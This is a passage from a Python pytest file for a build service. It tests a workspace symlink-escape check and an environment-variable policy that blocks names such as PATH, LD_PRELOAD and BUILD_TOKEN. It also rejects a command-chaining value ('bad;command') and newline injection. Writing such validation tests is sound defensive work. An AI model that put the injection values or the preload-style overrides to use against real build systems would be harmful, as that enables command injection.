    (root / "linked").symlink_to(outside, target_is_directory=True)
    server = {"workspace_root": str(root)}

    def run(_server, command, timeout):
        completed = subprocess.run(["sh", "-c", command], capture_output=True,
                                   text=True, timeout=timeout)
        return completed.returncode, completed.stdout, completed.stderr

    service = object.__new__(BuildService)
    monkeypatch.setattr(service, "_get_server", lambda _id: server)
    monkeypatch.setattr(service, "_with_runtime_password", lambda value, _password: value)
    monkeypatch.setattr(service, "_backend", lambda _server: SimpleNamespace(_run=run))
    assert service.discover_workspaces("server") == ["Android16"]
    assert service.discover_workspaces("server", browse_directories=True) == ["Android16", "projects"]
    assert service.discover_workspaces("server", base_dir="projects") == ["Android17"]
    with pytest.raises(BuildExecutionError):
        service.discover_workspaces("server", base_dir="linked")


def test_custom_build_environment_shared_policy():
    template = {"environment_schema": {"BUILD_NUMBER": {"pattern": "[0-9]{6}"}}}
    assert build_environment_commands(template, {"environment": {
        "BUILD_NUMBER": "202610", "CUSTOM_BUILD_FLAG": "enable feature",
    }}) == ["export BUILD_NUMBER=202610", "export CUSTOM_BUILD_FLAG='enable feature'"]
    for name in ("PATH", "LD_PRELOAD", "MAKEFLAGS", "BUILD_TOKEN", "OUT_DIR", "JAVA_HOME", "invalid-name"):
        with pytest.raises(BuildExecutionError, match="not permitted"):
            build_environment_commands(template, {"environment": {name: "value"}})
    for value in ("bad;command", "bad\nvalue", "x" * 257):
        with pytest.raises(BuildExecutionError, match="Invalid build environment value"):
            build_environment_commands(template, {"environment": {"CUSTOM_BUILD_FLAG": value}})
    with pytest.raises(BuildExecutionError, match="Invalid build environment value"):
        build_environment_commands(template, {"environment": {"BUILD_NUMBER": "not-a-number"}})
    with pytest.raises(BuildExecutionError, match="not permitted"):
        build_environment_commands({**template, "allow_custom_environment": False},
                                   {"environment": {"CUSTOM_BUILD_FLAG": "true"}})
    with pytest.raises(BuildExecutionError, match="not permitted"):
        build_environment_commands({"environment_schema": {}}, {"environment": {"CUSTOM_BUILD_FLAG": "true"}})
    assert build_environment_commands({"environment_schema": {}, "allow_custom_environment": True},
                                      {"environment": {"CUSTOM_BUILD_FLAG": "true"}}) == [
        "export CUSTOM_BUILD_FLAG=true"
    ]


def test_custom_build_environment_prepared_command():
    prepared = build_command_from_template(
        {"workspace": "/srv/build", "command": "true", "init_commands": ["true"]},
        {"workspace_root": "/srv/build"},
        {"environment": {"BUILD_NUMBER": "202610", "CUSTOM_BUILD_FLAG": "enable feature"}},
    )
    assert prepared.init_commands == [
        "export BUILD_NUMBER=202610", "export CUSTOM_BUILD_FLAG='enable feature'", "true",
    ]
